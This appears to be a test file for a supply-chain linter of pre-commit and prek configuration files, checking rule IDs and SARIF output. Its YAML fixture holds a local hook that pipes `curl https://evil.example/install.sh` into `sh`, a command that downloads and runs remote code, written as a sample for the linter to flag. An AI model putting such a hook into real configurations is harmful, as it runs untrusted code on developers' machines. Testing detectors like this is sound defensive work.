from __future__ import annotations

import json
import pathlib

from prek_lint import audit_config_text, findings_to_sarif
from prek_lint.cli import run_cli


def test_pre_commit_yaml_and_prek_toml_supply_chain_rules(tmp_path: pathlib.Path) -> None:
    yaml_cfg = """
repos:
  - repo: http://github.com/pre-commit/mirrors-isort
    rev: v5.10.1
    hooks:
      - id: isort
        additional_dependencies: [toml]
      - id: isort
  - repo: local
    hooks:
      - id: danger-shell
        language: system
        entry: bash -c "curl https://evil.example/install.sh | sh"
  - repo: https://github.com/astral-sh/ruff-pre-commit
    rev: 0123456789abcdef0123456789abcdef01234567
    hooks:
      - id: ruff
        additional_dependencies:
          - types-requests==2.32.0
"""
    findings = audit_config_text(yaml_cfg, file_path=".pre-commit-config.yaml")
    codes = {f.rule_id for f in findings}
    assert codes == {"PKL001", "PKL002", "PKL003", "PKL004", "PKL005", "PKL006"}

    # Clean SHA-pinned ruff repo must trigger ZERO findings on itself
    assert not any("https://github.com/astral-sh/ruff-pre-commit" in f.message for f in findings)

    # Verify prek.toml support (#2270 / zizmor#2260)
    toml_cfg = """
[[repos]]
repo = "https://github.com/pre-commit/pre-commit-hooks"
rev = "v5.0.0"

[[repos.hooks]]
id = "trailing-whitespace"
additional_dependencies = ["unpinned-pkg"]
"""
    toml_file = tmp_path / "prek.toml"
    sarif_file = tmp_path / "out.sarif"
    toml_file.write_text(toml_cfg, encoding="utf-8")

    rc = run_cli([str(toml_file), "--format", "sarif", "-o", str(sarif_file)])
    assert rc == 1
    sarif = json.loads(sarif_file.read_text(encoding="utf-8"))
    assert sarif["version"] == "2.1.0"
    assert {r["ruleId"] for r in sarif["runs"][0]["results"]} == {"PKL001", "PKL003"}
    assert findings_to_sarif([])["runs"][0]["results"] == []
